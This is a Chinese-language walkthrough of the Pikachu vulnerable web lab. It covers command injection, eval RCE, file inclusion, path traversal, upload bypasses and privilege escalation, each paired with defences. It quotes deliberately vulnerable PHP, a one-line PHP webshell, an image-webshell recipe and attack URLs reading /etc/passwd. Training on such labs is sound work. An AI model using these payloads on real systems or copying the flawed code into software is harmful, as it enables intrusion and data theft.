  - 同样的道理,因为需求设计，后台有时候也会把用户的输入作为代码的一部分进行执行，也就造成了远程代码执行漏洞。 不管是使用了代码执行的函数，还是使用了不安全的反序列化等等。 因此，如果需要给前端用户提供操作类的API接口，一定需要对接口输入的内容进行严格的判断，比如实施严格的白名单策略会是一个比较好的方法。

### exec “ping”

页面给了我们一个可以ping某个IP地址的表单，输入127.0.0.1试试

![img](./images/121.webp)

也许是因为docker的缘故并没有ping成功，这里使用网上的图片

我们来试试拼接别的命令

```
127.0.0.1 & ifconfig
```

![img](./images/122.webp)

可以看到后台并没有对命令进行处理，我们还可以通过尝试不同的命令进行攻击

来看看后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "rce_ping.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

//header("Content-type:text/html; charset=gbk");
$result='';

if(isset($_POST['submit']) && $_POST['ipaddress']!=null){
    $ip=$_POST['ipaddress'];
//     $check=explode('.', $ip);可以先拆分，然后校验数字以范围，第一位和第四位1-255，中间两位0-255
    if(stristr(php_uname('s'), 'windows')){
//         var_dump(php_uname('s'));
        $result.=shell_exec('ping '.$ip);//直接将变量拼接进来，没做处理
    }else {
        $result.=shell_exec('ping -c 4 '.$ip);
    }

}

?>
```

### exec “eval”

是一个输入字符的表单，测试后我们输入`phpinfo();`试试

![img](./images/123.webp)

服务器PHP对应的信息就被打印出来了

来看看后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "rce_evel.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

$html='';
if(isset($_POST['submit']) && $_POST['txt'] != null){
    if(@!eval($_POST['txt'])){
        $html.="<p>你喜欢的字符还挺奇怪的!</p>";

    }

}

?>
```

实际上，CTF和实际场景中的RCE千奇百怪，漏洞的利用方式也层出不穷，这里只做最简单基础的展示

## File Inclusion

### 概述

文件包含（File Inclusion）其实是一个功能。在各种开发语言中都提供了内置的文件包含函数，可以使开发人员在一个代码文件中直接包含（引入）另外一个代码文件。 比如 在PHP中提供文件包含函数：

- `include()`、`include_once()`
- `require()`、`require_once()`

大多数情况下，文件包含函数中包含的代码文件是固定的，因此也不会出现安全问题。 但是有些时候文件包含的代码文件被写成了一个变量，且这个变量可以由前端用户传进来。这种情况下，如果没有做足够的安全考虑，则可能会引发文件包含漏洞。 攻击着会指定一个意想不到的文件让包含函数去执行，从而造成恶意操作。 根据不同的配置环境，文件包含漏洞分为如下两种情况：

- 本地文件包含漏洞
  - 仅能够对服务器本地的文件进行包含，由于服务器上的文件并不是攻击者所能够控制的，因此该情况下，攻击着更多的会包含一些固定的系统配置文件，从而读取系统敏感信息。很多时候本地文件包含漏洞会结合一些特殊的文件上传漏洞，从而形成更大的威力
- 远程文件包含漏洞
  - 能够通过url地址对远程的文件进行包含，这意味着攻击者可以传入任意的代码，这种情况已经没什么能说的了，准备挂彩就完了。 因此，在web应用系统的功能设计上尽量不要让前端用户直接传变量给包含函数，就算如果非要这么做不可，也一定要做严格的白名单策略进行过滤

![img](./images/124.webp)

### File Inclusion（local）

页面上有一个下拉表单，可以选择不同的选项并弹出相关的内容

![img](./images/125.webp)

我们看看URL，发现这是一个通过GET请求访问服务器本地文件完成的页面变换

```
http://light.asuka39.top:9000/vul/fileinclude/fi_local.php?filename=file1.php&submit=%E6%8F%90%E4%BA%A4%E6%9F%A5%E8%AF%A2
```

来改一下URL

多敲几个`../`让其跳转到根目录，然后访问[`/etc/passwd`](http://c.biancheng.net/view/839.html)文件

```
http://light.asuka39.top:9000/vul/fileinclude/fi_local.php?filename=../../../../../../../etc/passwd&submit=%E6%8F%90%E4%BA%A4%E6%9F%A5%E8%AF%A2
```

![img](./images/126.webp)

操作系统的账号密码就被打印出来了

后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "fi_local.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','',
        'active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

$html='';
if(isset($_GET['submit']) && $_GET['filename']!=null){
    $filename=$_GET['filename'];
    include "include/$filename";//变量传进来直接包含,没做任何的安全限制
//     //安全的写法,使用白名单，严格指定包含的文件名
//     if($filename=='file1.php' || $filename=='file2.php' || $filename=='file3.php' || $filename=='file4.php' || $filename=='file5.php'){
//         include "include/$filename";

//     }
}

?>
```

### File Inclusion（remote）

远程文件包含漏洞成立的前提是需要php.ini（php5.4.34）配置

- `allow_url_fopen = on`（默认打开）
- `Allow_url_include = on`（默认关闭）

由于靶场是用docker配置的，修改php.ini略麻烦，这里用网上的图片演示

```
http://light.asuka39.top:9000/vul/fileinclude/fi_remote.php
```

pikachu内置了一个一句话木马文件

```php
http://light.asuka39.top:9000/test/yijuhua.txt
<?php

$myfile = fopen("yijuhua.php","w");
$txt = '<?php system($_GET[x]);?>';
fwrite($myfile,$txt);
fclose($myfile);

?>
```

修改一下URL（忽略掉没有变化的IP地址，才不是懒得搞）

```
http://light.asuka39.top:9000/vul/fileinclude/fi_remote.php?filename=http://light.asuka39.top:9000/test/yijuhua.txt&submit=%E6%8F%90%E4%BA%A4%E6%9F%A5%E8%AF%A2
```

一般传入的文件是在同级目录下，修改URL访问一下我们的一句话木马

```
http://light.asuka39.top:9000/vul/fileinclude/yijuhua.php?x=ls
```

![img](./images/127.png)

后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "fi_remote.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','',
        'active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

$html1='';
if(!ini_get('allow_url_include')){
    $html1.="<p style='color: red'>warning:你的allow_url_include没有打开,请在php.ini中打开了再测试该漏洞,记得修改后,重启中间件服务!</p>";
}
$html2='';
if(!ini_get('allow_url_fopen')){
    $html2.="<p style='color: red;'>warning:你的allow_url_fopen没有打开,请在php.ini中打开了再测试该漏洞,重启中间件服务!</p>";
}
$html3='';
if(phpversion()<='5.3.0' && !ini_get('magic_quotes_gpc')){
    $html3.="<p style='color: red;'>warning:你的magic_quotes_gpc打开了,请在php.ini中关闭了再测试该漏洞,重启中间件服务!</p>";
}

//远程文件包含漏洞,需要php.ini的配置文件符合相关的配置
$html='';
if(isset($_GET['submit']) && $_GET['filename']!=null){
    $filename=$_GET['filename'];
    include "$filename";//变量传进来直接包含,没做任何的安全限制
}

?>
```

### 漏洞防范

- 在功能设计上尽量不要将文件包含函数对应的文件放给前端进行选择和操作
- 过滤非法参数如`../`、`http://`、`https://`等
- 配置php.ini文件

  - `allow_url_fopen = off`
  - `Allow_url_include = off`
  - `magic_quotes_gpc = on`
- 通过白名单策略，仅允许包含运行指定文件
- *文件包含漏洞还可以配合文件上传漏洞发挥出更大的威力，此是后话*

## Unsafe Filedownload

### 概述

文件下载功能在很多web系统上都会出现，一般我们当点击下载链接，便会向后台发送一个下载请求，一般这个请求会包含一个需要下载的文件名称，后台在收到请求后 会开始执行下载代码，将该文件名对应的文件response给浏览器，从而完成下载。 如果后台在收到请求的文件名后,将其直接拼进下载文件的路径中而不对其进行安全判断的话，则可能会引发不安全的文件下载漏洞

此时如果 攻击者提交的不是一个程序预期的的文件名，而是一个精心构造的路径（比如`../../../etc/passwd`），则很有可能会直接将该指定的文件下载下来。 从而导致后台敏感信息（密码文件、源代码等）被下载。 所以，在设计文件下载功能时，如果下载的目标文件是由前端传进来的，则一定要对传进来的文件进行安全考虑

切记：所有与前端交互的数据都是不安全的，不能掉以轻心

### Unsafe Filedownload

来看到一个页面，点击人名即可下载对应的图片

![img](./images/128.webp)

右键新标签页中打开链接看看URL

```
http://light.asuka39.top:9000/vul/unsafedownload/execdownload.php?filename=kb.png
```

发现这是一个GET请求，我们改改文件目录

```
http://light.asuka39.top:9000/vul/unsafedownload/execdownload.php?filename=../../../../../../../etc/passwd
```

![img](./images/129.webp)

服务器操作系统的账号密码就被下载下来了

看看前后端源码片段

```php
<div class="page-content">

            <div id="usd_main" style="width: 600px;">
                <h2 class="title" >NBA 1996年   黄金一代</h2>
                <p class="mes" style="color: #1d6fa6;">Notice:点击球员名字即可下载头像图片！</p>
                <div class="png" style="float: left">
                    <img src="download/kb.png" /><br />
                    <a href="execdownload.php?filename=kb.png" >科比.布莱恩特</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/ai.png" /><br />
                    <a href="execdownload.php?filename=ai.png" >阿伦.艾弗森</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/ns.png" /><br />
                    <a href="execdownload.php?filename=ns.png" >史蒂夫.纳什</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/rayal.png" /><br />
                    <a href="execdownload.php?filename=rayal.png" >雷.阿伦</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/mbl.png" /><br />
                    <a href="execdownload.php?filename=mbl.png" >斯蒂芬.马布里</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/camby.png" /><br />
                    <a href="execdownload.php?filename=camby.png" >马库斯.坎比</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/pj.png" /><br />
                    <a href="execdownload.php?filename=pj.png" >斯托贾科维奇</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/bigben.png" /><br />
                    <a href="execdownload.php?filename=bigben.png" >本.华莱士</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/sks.png" /><br />
                    <a href="execdownload.php?filename=sks.png" >伊尔戈斯卡斯</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/oldfish.png" /><br />
                    <a href="execdownload.php?filename=oldfish.png" >德里克.费舍尔</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/smallane.png" /><br />
                    <a href="execdownload.php?filename=smallane.png" >杰梅因.奥尼尔</a>
                </div>

                <div class="png" style="float: left">
                    <img src="download/lmx.png" /><br />
                    <a href="execdownload.php?filename=lmx.png" >阿卜杜.拉希姆</a>
                </div>
            </div>
<?php

$PIKA_ROOT_DIR =  "../../";

include_once $PIKA_ROOT_DIR."inc/function.php";

header("Content-type:text/html;charset=utf-8");
// $file_name="cookie.jpg";
$file_path="download/{$_GET['filename']}";
//用以解决中文不能显示出来的问题
$file_path=iconv("utf-8","gb2312",$file_path);

//首先要判断给定的文件存在与否
if(!file_exists($file_path)){
    skip("你要下载的文件不存在，请重新下载", 'unsafe_down.php');
    return ;
}
$fp=fopen($file_path,"rb");
$file_size=filesize($file_path);
//下载文件需要用到的头
ob_clean();//输出前一定要clean一下，否则图片打不开
Header("Content-type: application/octet-stream");
Header("Accept-Ranges: bytes");
Header("Accept-Length:".$file_size);
Header("Content-Disposition: attachment; filename=".basename($file_path));
$buffer=1024;
$file_count=0;
//向浏览器返回数据

//循环读取文件流,然后返回到浏览器feof确认是否到EOF
while(!feof($fp) && $file_count<$file_size){

    $file_con=fread($fp,$buffer);
    $file_count+=$buffer;

    echo $file_con;
}
fclose($fp);

?>
```

可以看到后端只是对a标签做简单的拼接而未对标签做任何校验

### 防范措施

- 对传入的文件名进行严格的过滤和限定
- 对文件下载的目录进行严格的限定

## Unsafe Fileupload

### 概述

文件上传功能在web应用系统很常见，比如很多网站注册的时候需要上传头像、上传附件等等

当用户点击上传按钮后，后台会对上传的文件进行判断，比如是否是指定的类型、后缀名、大小等等，然后将其按照设计的格式进行重命名后存储在指定的目录

如果说后台对上传的文件没有进行任何的安全判断或者判断条件不够严谨，则攻击着可能会上传一些恶意的文件，比如一句话木马，从而导致后台服务器被webshell

所以，在设计文件上传功能时，一定要对传进来的文件进行严格的安全考虑，比如：

- 验证文件类型、后缀名、大小
- 验证文件的上传方式
- 对文件进行一定复杂的重命名
- 不要暴露文件上传后的路径

文件上传漏洞测试的流程

1. 对文件上传的地方按照要求上传文件，查看返回结果（路径、提示等）
2. 尝试上传不同类型的恶意文件（php文件等），分析结果
3. 查看HTML源码，看是否通过JavaScript在前端做了上传限制、是否可以绕过
4. 尝试使用不同方式绕过，如黑白名单绕过、MIME类型绕过、目录0x00截断绕过等
5. 猜测或结合其他类型漏洞（如敏感信息泄露等）得到木马路径，连接测试

### client check

页面里是一个上传图片的表单，我们上传个一句话木马试试

![img](./images/130.webp)

立即弹出窗口警告不允许上传txt文件，合理猜测文件类型限定是写在前端的

看看前端代码

```html
<div class="page-content">
            <div id="usu_main">
                <p class="title">这里只允许上传图片o！</p>
                <form class="upload" method="post" enctype="multipart/form-data"  action="">
                    <input class="uploadfile" type="file"  name="uploadfile" onchange="checkFileExt(this.value)"/><br />
                    <input class="sub" type="submit" name="submit" value="开始上传" />
                </form>
</div>
```

选中文件时前端会调用JavaScript的`checkFileExt()`方法

```html
<script>
    function checkFileExt(filename)
    {
        var flag = false; //状态
        var arr = ["jpg","png","gif"];
        //取出上传文件的扩展名
        var index = filename.lastIndexOf(".");
        var ext = filename.substr(index+1);
        //比较
        for(var i=0;i<arr.length;i++)
        {
            if(ext == arr[i])
            {
                flag = true; //一旦找到合适的，立即退出循环
                break;
            }
        }
        //条件判断
        if(!flag)
        {
            alert("上传的文件不符合要求，请重新选择！");
            location.reload(true);
        }
    }
</script>
```

但是一切写在前端的防护都是不靠谱的

我们删掉上传按钮的方法调用再来上传试试

![img](./images/131.webp)

上传成功了，甚至还给了我们半个路径什么菩萨

访问一下

![img](./images/132.png)

这里只简单演示，不做其他操作了其实是传错文件了

### MIME type

多用途互联网邮件扩展类型MIME（Multipurpose Internet Mail Extensions）是设定某种扩展名的文件用一种应用程序打开的方式类型。当该扩展名文件被访问的时候，浏览器会自动使用指定应用程序来打开，多用于指定一些客户端自定义的文件名以及一些媒体文件打开方式

每个MIME类型由两部分组成，前面是数据的大类型，例如声音、图像等，后面定义具体的种类

常见的MIME类型有

- 超文本标记语言文本：.html text/html
- 普通文本：.txt text/plain
- RTF文本：.rtf application/rtf
- GIF文本：.gif image/gif
- JPEG图形：.ipeg、.jpg image/jpeg

通过使用PHP的全局数组`$_FILES`，我们可以从客户计算机向远程服务器上传文件

第一个参数是表单的input name，第二个下标可以是`"name"`、`"type"`、`"size"`、`"tmp_name"`或`"error"`

- `$_FILES["file"]["name"]`：上传文件的名称
- `$_FILES["file"]["type"]`：上传文件的类型
- `$_FILES["file"]["size"]`：上传文件的大小，以字节计
- `$_FILES["file"]["tmp_name"]`：存储在服务器的文件的临时副本的名称
- `$_FILES["file"]["error"]`：由文件上传导致的错误代码

依旧是上传文件，不过这次做了MIME类型验证

![img](./images/133.png)

来看看后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "clientcheck.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}
$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';
include_once $PIKA_ROOT_DIR.'inc/uploadfunction.php';

$html='';
if(isset($_POST['submit'])){
//     var_dump($_FILES);
    $mime=array('image/jpg','image/jpeg','image/png');//指定MIME类型,这里只是对MIME类型做了判断。
    $save_path='uploads';//指定在当前目录建立一个目录
    $upload=upload_sick('uploadfile',$mime,$save_path);//调用函数
    if($upload['return']){
        $html.="<p class='notice'>文件上传成功</p><p class='notice'>文件保存的路径为：{$upload['new_path']}</p>";
    }else{
        $html.="<p class=notice>{$upload['error']}</p>";
    }
}

?>
//只通过MIME类型验证了一下图片类型，其他的无验证,upsafe_upload_check.php
function upload_sick($key,$mime,$save_path){
    $arr_errors=array(
        1=>'上传的文件超过了 php.ini中 upload_max_filesize 选项限制的值',
        2=>'上传文件的大小超过了 HTML 表单中 MAX_FILE_SIZE 选项指定的值',
        3=>'文件只有部分被上传',
        4=>'没有文件被上传',
        6=>'找不到临时文件夹',
        7=>'文件写入失败'
    );
    if(!isset($_FILES[$key]['error'])){
        $return_data['error']='请选择上传文件！';
        $return_data['return']=false;
        return $return_data;
    }
    if ($_FILES[$key]['error']!=0) {
        $return_data['error']=$arr_errors[$_FILES[$key]['error']];
        $return_data['return']=false;
        return $return_data;
    }
    //验证一下MIME类型
    if(!in_array($_FILES[$key]['type'], $mime)){
        $return_data['error']='上传的图片只能是jpg,jpeg,png格式的！';
        $return_data['return']=false;
        return $return_data;
    }
    //新建一个保存文件的目录
    if(!file_exists($save_path)){
        if(!mkdir($save_path,0777,true)){
            $return_data['error']='上传文件保存目录创建失败，请检查权限!';
            $return_data['return']=false;
            return $return_data;
        }
    }
    $save_path=rtrim($save_path,'/').'/';//给路径加个斜杠
    if(!move_uploaded_file($_FILES[$key]['tmp_name'],$save_path.$_FILES[$key]['name'])){
        $return_data['error']='临时文件移动失败，请检查权限!';
        $return_data['return']=false;
        return $return_data;
    }
    //如果以上都通过了，则返回这些值，存储的路径，新的文件名（不要暴露出去）
    $return_data['new_path']=$save_path.$_FILES[$key]['name'];
    $return_data['return']=true;
    return $return_data;

}
```

这里其实是用`$_FILES["file"]`获取了文件类型并进行比较，但`$_FILES`是从浏览器的http header进行信息获取的

逻辑搞懂了，我们来抓个包

先上传正常的图片

![img](./images/134.webp)

复制一下正常的`Content-Type`

再来上传我们的一句话木马，改一下`Content-Type`

![img](./images/135.webp)

![img](./images/136.webp)

可以看到文件被成功上传了

剩下的就和之前一样了，不再赘述

![img](./images/137.png)

### Getimagesize

`Getimagesize()`函数返回的结果中有文件的类型和文件大小，函数会通过判断文件头来判断是否是图片

但我们可以通过伪造文件头来绕过函数

图片木马的制作有几种方法

- 直接伪造文件头
- Windows下CMD：

  ```powershell
  copy /b test.png + muma.php muma.png
  ```

  - 命令意为在test.png尾部拼接muma.php生成新文件muma.png
- 使用开源软件[GIMP](https://www.gimp.org/)，通过增加备注写入执行命令

我们使用第二个方法

![img](./images/138.webp)

**没有樱之刻玩我要死了**

```
F210h: 3D 61 00 00 00 00 49 45 4E 44 AE 42 60 82 3C 3F  =a....IEND®B`‚<?
F220h: 70 68 70 0A 2F 2A 2A 0A 20 2A 20 43 72 65 61 74  php./**. * Creat
F230h: 65 64 20 62 79 20 72 75 6E 6E 65 72 2E 68 61 6E  ed by runner.han
F240h: 0A 20 2A 20 54 68 65 72 65 20 69 73 20 6E 6F 74  . * There is not
F250h: 68 69 6E 67 20 6E 65 77 20 75 6E 64 65 72 20 74  hing new under t
F260h: 68 65 20 73 75 6E 0A 20 2A 2F 0A 0A 70 68 70 69  he sun. */..phpi
F270h: 6E 66 6F 28 29 3B 0A 0A 0A 3F 3E 00 00 00 00 00  nfo();...?>
```

得到一张可以正常显示的图片，但是文件尾后多了之前的一句话木马

上传，URL访问

```
http://light.asuka39.top:9000/vul/unsafeupload/uploads/phpinfo.png
```

![img](./images/139.webp)

当然，此时代码还未被执行

还记得之前文件包含漏洞的本地文件包含吗，我们来利用这个漏洞

`include()`函数处理目标文件时会无视错误代码直至遇到正确的代码，我们可以利用这种特性让它来执行图片木马

我们来拼接一下文件包含漏洞的URL，其中`../`的数量需要一个个尝试，实际场景中我们可能需要爆破路径

```
http://light.asuka39.top:9000/vul/fileinclude/fi_local.php?filename=../../unsafeupload/uploads/phpinfo.png&submit=提交查询
```

![img](./images/140.webp)

![img](./images/141.webp)

翻到下面可以看到`phpinfo()`已经被执行

### 防范措施

- 不在前端使用JavaScript实施上传限制策略
- 通过服务端对上传文件进行限制
  - 进行多条件组合检查，如文件大小、路径、扩展名、文件类型、文件完整性
  - 对上传的文件在服务器上存储时根据合理的命名规则进行重命名
  - 对服务端上传文件的目录进行权限控制（比如只读），限制执行权限带来的危害

## Over Permission

### 概述

如果使用A用户的权限去操作B用户的数据，A的权限小于B的权限，如果能够成功操作，则称之为越权操作

- 水平越权
  - 用户A和用户B属于同级用户，但不能操作彼此的信息
  - 用户A若越权操作用户B的信息则成为水平越权
- 垂直越权
  - 用户A权限低于用户B
  - 用户A若越权操作用户B的信息则被称为垂直越权

越权漏洞形成的原因是后台使用了不合理的权限校验规则。 一般越权漏洞容易出现在权限页面（需要登录的页面）增、删、改、查的的地方，当用户对权限页面内的信息进行这些操作时，后台需要对当前用户的权限进行校验，看其是否具备操作的权限，从而给出响应，而如果校验的规则过于简单则容易出现越权漏洞

由于每个应用系统的用户对应的权限是根据业务功能划分的，具有多样性，因此越权漏洞很难通过工具扫描出来，需要手动测试

因此，开发人员和后台管理在权限管理中应该遵守

- 使用最小权限原则对用户进行赋权
- 使用合理（严格）的权限校验规则
- 使用后台登录态作为条件进行权限判断

### 水平越权

首先登录一下，查询个人信息

![img](./images/142.webp)

检查一下地址栏，发现刚刚的提交按钮只做了一个GET请求

```
http://light.asuka39.top:9000/vul/overpermission/op1/op1_mem.php?username=lili&submit=%E7%82%B9%E5%87%BB%E6%9F%A5%E7%9C%8B%E4%B8%AA%E4%BA%BA%E4%BF%A1%E6%81%AF
```

我们修改一下URL试试

```
http://light.asuka39.top:9000/vul/overpermission/op1/op1_mem.php?username=lucy&submit=%E7%82%B9%E5%87%BB%E6%9F%A5%E7%9C%8B%E4%B8%AA%E4%BA%BA%E4%BF%A1%E6%81%AF
```

![img](./images/143.webp)

这样就越权成功了

后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "op1_login.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}
$PIKA_ROOT_DIR =  "../../../";
include_once $PIKA_ROOT_DIR . 'header.php';
include_once $PIKA_ROOT_DIR.'inc/mysql.inc.php';
include_once $PIKA_ROOT_DIR.'inc/function.php';
include_once $PIKA_ROOT_DIR.'inc/config.inc.php';

$link=connect();
// 判断是否登录，没有登录不能访问
if(!check_op_login($link)){
    header("location:op1_login.php");
}
$html='';
if(isset($_GET['submit']) && $_GET['username']!=null){
    //没有使用session来校验,而是使用的传进来的值，权限校验出现问题,这里应该跟登录态关系进行绑定
    $username=escape($link, $_GET['username']);
    $query="select * from member where username='$username'";
    $result=execute($link, $query);
    if(mysqli_num_rows($result)==1){
        $data=mysqli_fetch_assoc($result);
        $uname=$data['username'];
        $sex=$data['sex'];
        $phonenum=$data['phonenum'];
        $add=$data['address'];
        $email=$data['email'];
        $html.=<<<A
<div id="per_info">
   <h1 class="per_title">hello,{$uname},你的具体信息如下：</h1>
   <p class="per_name">姓名:{$uname}</p>
   <p class="per_sex">性别:{$sex}</p>
   <p class="per_phone">手机:{$phonenum}</p>
   <p class="per_add">住址:{$add}</p>
   <p class="per_email">邮箱:{$email}</p>
</div>
A;
    }
}

if(isset($_GET['logout']) && $_GET['logout'] == 1){
    session_unset();
    session_destroy();
    setcookie(session_name(),'',time()-3600,'/');
    header("location:op1_login.php");
}

?>
```

### 垂直越权

同样是先登录

![img](./images/144.webp)

![img](./images/145.webp)

我们发现普通用户只有查看列表的权限而管理员有增删用户的权限（左管理右普通）

我们先通过管理员用户增加一个用户a

![img](./images/146.webp)

然后退出登录

BurpSuite抓个包，Repeat一下

![img](./images/147.webp)

![img](./images/148.webp)

发现后台并没有增加用户，页面也被重定向至登录页面要求登录了

这是因为我们刚刚退出了管理员账号的登录状态

我们登录普通用户抓个包，复制登录态的Cookie到管理员的数据包中再来提交试试

![img](./images/149.webp)

![img](./images/150.webp)

这样就越权成功了

看看后端源码

首先是登录页面

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "op1_login.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}
$PIKA_ROOT_DIR =  "../../../";
include_once $PIKA_ROOT_DIR . 'header.php';
include_once $PIKA_ROOT_DIR.'inc/mysql.inc.php';
include_once $PIKA_ROOT_DIR.'inc/function.php';
include_once $PIKA_ROOT_DIR.'inc/config.inc.php';
$link=connect();

$html="";
if(isset($_POST['submit'])){
    if($_POST['username']!=null && $_POST['password']!=null){
        $username=escape($link, $_POST['username']);
        $password=escape($link, $_POST['password']);//转义，防注入
        $query="select * from users where username='$username' and password=md5('$password')";
        $result=execute($link, $query);
        if(mysqli_num_rows($result)==1){
            $data=mysqli_fetch_assoc($result);
            if($data['level']==1){//如果级别是1，进入admin.php
                $_SESSION['op2']['username']=$username;
                $_SESSION['op2']['password']=sha1(md5($password));
                $_SESSION['op2']['level']=1;
                header("location:op2_admin.php");
            }
            if($data['level']==2){//如果级别是2，进入user.php
                $_SESSION['op2']['username']=$username;
                $_SESSION['op2']['password']=sha1(md5($password));
                $_SESSION['op2']['level']=2;
                header("location:op2_user.php");
            }
        }else{
            //查询不到，登录失败
            $html.="<p>登录失败,请重新登录</p>";
        }
    }
}

//只要退到这个界面就先清除登录状态，需要重新登录
//session_unset();
//session_destroy();
//setcookie(session_name(),'',time()-3600,'/');

?>
```

然后来看看管理员操作

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "op2_admin_edit.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}
$PIKA_ROOT_DIR =  "../../../";
include_once $PIKA_ROOT_DIR . 'header.php';
include_once $PIKA_ROOT_DIR.'inc/mysql.inc.php';
include_once $PIKA_ROOT_DIR.'inc/function.php';
include_once $PIKA_ROOT_DIR.'inc/config.inc.php';

$link=connect();
// 判断是否登录，没有登录不能访问
//这里只是验证了登录状态，并没有验证级别，所以存在越权问题。
if(!check_op2_login($link)){
    header("location:op2_login.php");
    exit();
}
if(isset($_POST['submit'])){
    if($_POST['username']!=null && $_POST['password']!=null){//用户名密码必填
        $getdata=escape($link, $_POST);//转义
        $query="insert into member(username,pw,sex,phonenum,email,address) values('{$getdata['username']}',md5('{$getdata['password']}'),'{$getdata['sex']}','{$getdata['phonenum']}','{$getdata['email']}','{$getdata['address']}')";
        $result=execute($link, $query);
        if(mysqli_affected_rows($link)==1){//判断是否插入
            header("location:op2_admin.php");
        }else {
            $html.="<p>修改失败,请检查下数据库是不是还是活着的</p>";
        }
    }
}

if(isset($_GET['logout']) && $_GET['logout'] == 1){
    session_unset();
    session_destroy();
    setcookie(session_name(),'',time()-3600,'/');
    header("location:op2_login.php");
}

?>
```

然后是检查登录函数

```php
/*op2的check login*/
function check_op2_login($link){
    if(isset($_SESSION['op2']['username']) && isset($_SESSION['op2']['password'])){
        $query="select * from users where username='{$_SESSION['op2']['username']}' and sha1(password)='{$_SESSION['op2']['password']}'";
        $result=execute($link,$query);
        if(mysqli_num_rows($result)==1){
            return true;
        }else{
            return false;
        }
    }else{
        return false;
    }
```

函数只是判断了用户是否登录而为判断用户的权限，这就留下了漏洞

因为需要抓到管理员的数据包，可能还需要配合更多漏洞和木马才能完成攻击，所以垂直越权在实际操作上难度相当大，但一旦攻击成功就危害极高，因此万万不能掉以轻心

## ../../

### 概述

